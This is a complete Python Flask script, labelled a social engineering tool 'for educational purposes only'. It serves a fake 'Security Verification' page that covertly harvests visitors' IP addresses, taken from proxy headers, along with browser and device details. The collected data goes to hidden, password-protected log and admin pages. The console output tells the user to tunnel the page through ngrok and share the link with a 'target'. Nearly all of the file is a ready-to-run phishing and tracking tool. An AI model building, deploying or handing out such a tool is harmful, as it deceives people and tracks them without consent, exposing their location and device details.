#!/usr/bin/env python3
import os
import sys
import subprocess
import time
import threading
import secrets
from flask import Flask, request, jsonify
from datetime import datetime

# Global variable to store visitor data
visitors_log = []

# Generate secure random password and paths
ADMIN_PASSWORD = secrets.token_hex(8)  # Random password
SECRET_LOGS_PATH = secrets.token_hex(8)  # Random logs URL
SECRET_ADMIN_PATH = secrets.token_hex(8)  # Random admin URL

app = Flask(__name__)

def save_secret_urls():
    """Save secret URLs to file for easy access"""
    with open('secret_urls.txt', 'w') as f:
        f.write("=" * 50 + "\n")
        f.write("🔐 SIMPLE SE TOOL - SECRET URLs\n")
        f.write("=" * 50 + "\n")
        f.write(f"🔑 Password: {ADMIN_PASSWORD}\n")
        f.write(f"📊 Logs URL: http://localhost:5000/{SECRET_LOGS_PATH}?password={ADMIN_PASSWORD}\n")
        f.write(f"⚙️  Admin URL: http://localhost:5000/{SECRET_ADMIN_PATH}?password={ADMIN_PASSWORD}\n")
        f.write(f"🎯 Main Page: http://localhost:5000\n")
        f.write("\n")
        f.write(f"📅 Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write("⚠️  Keep this file secure!\n")
        f.write("=" * 50 + "\n")
    
    print(f"💾 Secret URLs saved to: secret_urls.txt")

@app.route('/')
def home():
    """Main phishing page"""
    return '''
    <!DOCTYPE html>
    <html>
    <head>
        <title>Security Verification</title>
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <style>
            body {
                font-family: Arial, sans-serif;
                max-width: 600px;
                margin: 100px auto;
                padding: 20px;
                background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
                color: white;
            }
            .container {
                background: rgba(255,255,255,0.1);
                padding: 30px;
                border-radius: 15px;
                backdrop-filter: blur(10px);
                text-align: center;
            }
            .loader {
                border: 5px solid #f3f3f3;
                border-radius: 50%;
                border-top: 5px solid #3498db;
                width: 50px;
                height: 50px;
                animation: spin 2s linear infinite;
                margin: 20px auto;
            }
            @keyframes spin {
                0% { transform: rotate(0deg); }
                100% { transform: rotate(360deg); }
            }
        </style>
    </head>
    <body>
        <div class="container">
            <h2>🔒 Security Verification</h2>
            <p>Checking your device compatibility and security...</p>
            <div class="loader"></div>
            <p id="status">Initializing security scan...</p>
        </div>

        <script>
            // Collect device information
            const deviceInfo = {
                screen: `${screen.width}x${screen.height}`,
                platform: navigator.platform,
                language: navigator.language,
                userAgent: navigator.userAgent,
                cookies: navigator.cookieEnabled,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                javaEnabled: navigator.javaEnabled(),
                pdfEnabled: navigator.pdfViewerEnabled,
                hardwareConcurrency: navigator.hardwareConcurrency || 'Unknown',
                deviceMemory: navigator.deviceMemory || 'Unknown'
            };

            // Send data to server
            fetch('/collect', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify(deviceInfo)
            })
            .then(response => response.json())
            .then(data => {
                document.getElementById('status').innerHTML = 
                    '<span style="color: #4CAF50;">✅ Security scan completed</span><br>' +
                    '<small>Your device has been verified</small>';
            })
            .catch(error => {
                document.getElementById('status').innerHTML = 
                    '<span style="color: #FF9800;">⚠️ Scan completed with warnings</span>';
            });

            // Update status messages
            const messages = [
                "Checking browser security...",
                "Verifying device compatibility...",
                "Scanning for vulnerabilities...",
                "Finalizing security assessment..."
            ];
            
            let currentMessage = 0;
            setInterval(() => {
                if (currentMessage < messages.length) {
                    document.getElementById('status').textContent = messages[currentMessage];
                    currentMessage++;
                }
            }, 1500);
        </script>
    </body>
    </html>
    '''

@app.route('/collect', methods=['POST'])
def collect_info():
    """Endpoint to collect device information"""
    data = request.json
    
    # Get real IP from ngrok headers
    def get_real_ip():
        # Common headers that contain real IP
        headers_to_check = [
            'X-Forwarded-For',
            'X-Real-IP', 
            'X-Forwarded',
            'Forwarded-For',
            'Forwarded',
            'CF-Connecting-IP',  # Cloudflare
            'True-Client-IP'     # Akamai
        ]
        
        for header in headers_to_check:
            ip = request.headers.get(header)
            if ip:
                # X-Forwarded-For can contain multiple IPs
                if ',' in ip:
                    ip = ip.split(',')[0].strip()
                return ip
                
        # Fallback to remote_addr
        return request.remote_addr
    
    real_ip = get_real_ip()
    
    visitor_data = {
        'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
        'ip': real_ip,
        'user_agent': request.headers.get('User-Agent'),
        'screen': data.get('screen', 'Unknown'),
        'platform': data.get('platform', 'Unknown'),
        'language': data.get('language', 'Unknown'),
        'timezone': data.get('timezone', 'Unknown'),
        'cookies': data.get('cookies', 'Unknown'),
        'hardware': f"{data.get('hardwareConcurrency', 'Unknown')} cores, {data.get('deviceMemory', 'Unknown')}GB RAM",
        'ngrok_ip': request.remote_addr  # Also store ngrok's IP for debugging
    }
    
    visitors_log.append(visitor_data)
    
    # Display in console
    print(f"\n🎯 NEW VISITOR #{len(visitors_log)}")
    print(f"   📅 Time: {visitor_data['timestamp']}")
    print(f"   🌐 Real IP: {visitor_data['ip']}")
    print(f"   🔄 Ngrok IP: {visitor_data['ngrok_ip']}")
    print(f"   💻 Platform: {visitor_data['platform']}")
    print(f"   🖥️  Screen: {visitor_data['screen']}")
    print(f"   🗣️  Language: {visitor_data['language']}")
    print(f"   ⏰ Timezone: {visitor_data['timezone']}")
    print(f"   🔧 Hardware: {visitor_data['hardware']}")
    print(f"   🌐 Browser: {visitor_data['user_agent'][:80]}...")
    
    return jsonify({'status': 'success', 'message': 'Device verified successfully'})

def check_password():
    """Check if provided password is correct"""
    provided_password = request.args.get('password', '')
    return provided_password == ADMIN_PASSWORD

@app.route(f'/{SECRET_LOGS_PATH}')
def secret_logs():
    """Secret logs page - requires password"""
    if not check_password():
        return '''
        <!DOCTYPE html>
        <html>
        <head>
            <title>Access Denied</title>
            <style>
                body { font-family: Arial; margin: 100px; text-align: center; background: #f5f5f5; }
                .container { background: white; padding: 40px; border-radius: 10px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
                input { padding: 10px; margin: 10px; width: 200px; }
                button { padding: 10px 20px; background: #3498db; color: white; border: none; border-radius: 5px; }
            </style>
        </head>
        <body>
            <div class="container">
                <h2>🔒 Authentication Required</h2>
                <p>Enter password to view logs:</p>
                <form>
                    <input type="password" name="password" placeholder="Enter password" required>
                    <button type="submit">Login</button>
                </form>
            </div>
        </body>
        </html>
        ''', 401
    
    """Display all collected logs in a nice table"""
    html = f'''
    <!DOCTYPE html>
    <html>
    <head>
        <title>Visitor Logs - Simple SE Tool</title>
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <meta http-equiv="refresh" content="5">
        <style>
            body {{
                font-family: Arial, sans-serif;
                margin: 20px;
                background: #f5f5f5;
            }}
            .container {{
                max-width: 1200px;
                margin: 0 auto;
                background: white;
                padding: 20px;
                border-radius: 10px;
                box-shadow: 0 2px 10px rgba(0,0,0,0.1);
            }}
            .header {{
                background: #2c3e50;
                color: white;
                padding: 20px;
                border-radius: 10px 10px 0 0;
                margin: -20px -20px 20px -20px;
            }}
            .stats {{
                display: grid;
                grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
                gap: 15px;
                margin: 20px 0;
            }}
            .stat-card {{
                background: #ecf0f1;
                padding: 15px;
                border-radius: 8px;
                text-align: center;
            }}
            .stat-number {{
                font-size: 24px;
                font-weight: bold;
                color: #2c3e50;
            }}
            table {{
                width: 100%;
                border-collapse: collapse;
                margin: 20px 0;
            }}
            th, td {{
                padding: 12px;
                text-align: left;
                border-bottom: 1px solid #ddd;
            }}
            th {{
                background: #34495e;
                color: white;
            }}
            tr:hover {{
                background: #f9f9f9;
            }}
            .badge {{
                background: #3498db;
                color: white;
                padding: 4px 8px;
                border-radius: 12px;
                font-size: 12px;
            }}
            .ip-real {{
                color: #27ae60;
                font-weight: bold;
            }}
            .ip-ngrok {{
                color: #e74c3c;
                font-size: 12px;
            }}
            .logout {{
                float: right;
                background: #e74c3c;
                color: white;
                padding: 8px 15px;
                text-decoration: none;
                border-radius: 5px;
            }}
        </style>
    </head>
    <body>
        <div class="container">
            <div class="header">
                <h1>📊 Visitor Logs - Real Time</h1>
                <p>Auto-refreshing every 5 seconds | <a href="/{SECRET_LOGS_PATH}?password={ADMIN_PASSWORD}" class="logout">🔄 Refresh</a></p>
            </div>
            
            <div class="stats">
                <div class="stat-card">
                    <div class="stat-number">{len(visitors_log)}</div>
                    <div>Total Visitors</div>
                </div>
                <div class="stat-card">
                    <div class="stat-number">{len(set(v['ip'] for v in visitors_log))}</div>
                    <div>Unique IPs</div>
                </div>
                <div class="stat-card">
                    <div class="stat-number">{(visitors_log[-1]['timestamp'] if visitors_log else 'No data')}</div>
                    <div>Last Activity</div>
                </div>
            </div>
    '''
    
    if visitors_log:
        html += '''
            <table>
                <thead>
                    <tr>
                        <th>#</th>
                        <th>Time</th>
                        <th>Real IP</th>
                        <th>Platform</th>
                        <th>Screen</th>
                        <th>Language</th>
                    </tr>
                </thead>
                <tbody>
        '''
        
        for i, visitor in enumerate(reversed(visitors_log), 1):
            html += f'''
                    <tr>
                        <td><strong>#{len(visitors_log) - i + 1}</strong></td>
                        <td><span class="badge">{visitor['timestamp']}</span></td>
                        <td>
                            <span class="ip-real">{visitor['ip']}</span><br>
                            <small class="ip-ngrok">Ngrok: {visitor['ngrok_ip']}</small>
                        </td>
                        <td>{visitor['platform']}</td>
                        <td>{visitor['screen']}</td>
                        <td>{visitor['language']}</td>
                    </tr>
            '''
        
        html += '''
                </tbody>
            </table>
        '''
    else:
        html += '''
            <div style="text-align: center; padding: 40px;">
                <h3>No visitors yet</h3>
                <p>Share your ngrok URL to start collecting data</p>
            </div>
        '''
    
    html += '''
        </div>
    </body>
    </html>
    '''
    
    return html

@app.route(f'/{SECRET_ADMIN_PATH}')
def secret_admin():
    """Secret admin panel - requires password"""
    if not check_password():
        return '''
        <!DOCTYPE html>
        <html>
        <head>
            <title>Access Denied</title>
            <style>
                body { font-family: Arial; margin: 100px; text-align: center; background: #f5f5f5; }
                .container { background: white; padding: 40px; border-radius: 10px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
            </style>
        </head>
        <body>
            <div class="container">
                <h2>🔒 Access Denied</h2>
                <p>Authentication required</p>
            </div>
        </body>
        </html>
        ''', 401
    
    return f'''
    <!DOCTYPE html>
    <html>
    <head>
        <title>Admin Panel - Simple SE Tool</title>
        <style>
            body {{ font-family: Arial; margin: 40px; background: #f0f2f5; }}
            .container {{ max-width: 800px; margin: 0 auto; }}
            .card {{ background: white; padding: 30px; margin: 20px 0; border-radius: 10px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }}
            .btn {{ display: block; padding: 15px; margin: 10px 0; background: #3498db; color: white; text-decoration: none; border-radius: 5px; text-align: center; }}
            .btn:hover {{ background: #2980b9; }}
            .btn-logs {{ background: #e74c3c; }}
            .btn-logs:hover {{ background: #c0392b; }}
            .secret-url {{ background: #2c3e50; color: white; padding: 10px; border-radius: 5px; font-family: monospace; margin: 10px 0; }}
        </style>
    </head>
    <body>
        <div class="container">
            <div class="card">
                <h2>🚀 Simple SE Tool - Admin Panel</h2>
                <p><strong>Password:</strong> {ADMIN_PASSWORD}</p>
                
                <a href="/{SECRET_LOGS_PATH}?password={ADMIN_PASSWORD}" class="btn btn-logs">📊 View Live Logs</a>
                <a href="/" class="btn">🔗 View Main Phishing Page</a>
                
                <div style="margin-top: 20px; padding: 15px; background: #ecf0f1; border-radius: 5px;">
                    <h3>📈 Current Stats:</h3>
                    <p><strong>Total Visitors:</strong> {len(visitors_log)}</p>
                    <p><strong>Unique Real IPs:</strong> {len(set(v['ip'] for v in visitors_log))}</p>
                </div>
                
                <div style="margin-top: 20px; padding: 15px; background: #34495e; color: white; border-radius: 5px;">
                    <h3>🔐 Your Secret URLs:</h3>
                    <p><strong>Logs URL:</strong></p>
                    <div class="secret-url">/{SECRET_LOGS_PATH}?password={ADMIN_PASSWORD}</div>
                    <p><strong>Admin URL:</strong></p>
                    <div class="secret-url">/{SECRET_ADMIN_PATH}?password={ADMIN_PASSWORD}</div>
                </div>
            </div>
        </div>
    </body>
    </html>
    '''

# Hide public routes
@app.route('/logs')
def public_logs():
    return "404 Page Not Found", 404

@app.route('/admin')
def public_admin():
    return "404 Page Not Found", 404

def check_requirements():
    """Check if required packages are installed"""
    try:
        import flask
        print("✅ Flask is installed")
        return True
    except ImportError:
        print("❌ Flask is not installed")
        return False

def install_requirements():
    """Install required packages"""
    print("📦 Installing Flask...")
    try:
        subprocess.check_call([sys.executable, "-m", "pip", "install", "flask"])
        print("✅ Flask installed successfully!")
        return True
    except Exception as e:
        print(f"❌ Installation failed: {e}")
        return False

def start_server(port=5000):
    """Start the web server"""
    print(f"🖥️  Starting web server on port {port}...")
    app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)

def main():
    print("🚀 Simple Social Engineering Tool")
    print("=" * 60)
    print("⚠️  FOR EDUCATIONAL PURPOSES ONLY")
    print("=" * 60)
    
    # Check requirements
    if not check_requirements():
        print("\nThis is your first time running this tool.")
        choice = input("Do you want to install Flask automatically? (y/n): ")
        if choice.lower() == 'y':
            if not install_requirements():
                print("❌ Please install manually: pip install flask")
                return
        else:
            print("❌ Cannot run without Flask.")
            return
    
    # Save secret URLs to file
    save_secret_urls()
    
    # Start server in background thread
    port = 5000
    server_thread = threading.Thread(target=start_server, args=(port,))
    server_thread.daemon = True
    server_thread.start()
    
    # Wait for server to start
    time.sleep(3)
    
    print(f"\n✅ Local Server Started Successfully!")
    print("=" * 60)
    print(f"🌐 PUBLIC PAGE (Share with target):")
    print(f"   🎯 http://localhost:{port}")
    print("")
    print(f"🔐 SECRET PAGES (For you only):")
    print(f"   📊 Live Logs: http://localhost:{port}/{SECRET_LOGS_PATH}?password={ADMIN_PASSWORD}")
    print(f"   ⚙️  Admin Panel: http://localhost:{port}/{SECRET_ADMIN_PATH}?password={ADMIN_PASSWORD}")
    print("")
    print(f"🔑 PASSWORD: {ADMIN_PASSWORD}")
    print("=" * 60)
    print(f"💾 Secret URLs saved to: secret_urls.txt")
    print("=" * 60)
    
    print("\n📡 NOW SET UP NGROK:")
    print("1. Install ngrok (if not installed):")
    print("   Termux: pkg install ngrok")
    print("   Linux:  Follow instructions at ngrok.com/download")
    print("\n2. Start ngrok tunnel:")
    print(f"   ngrok http {port}")
    print("\n3. Share MAIN URL with target:")
    print("   https://your-ngrok-url.ngrok.io")
    print("\n4. You monitor via SECRET URLs (see above or secret_urls.txt)")
    print("=" * 60)
    
    print("\n📊 Waiting for visitors...")
    print("🛑 Press Ctrl+C to stop the server\n")
    
    try:
        # Keep the main thread alive
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n🛑 Server stopped!")

if __name__ == "__main__":
    main()
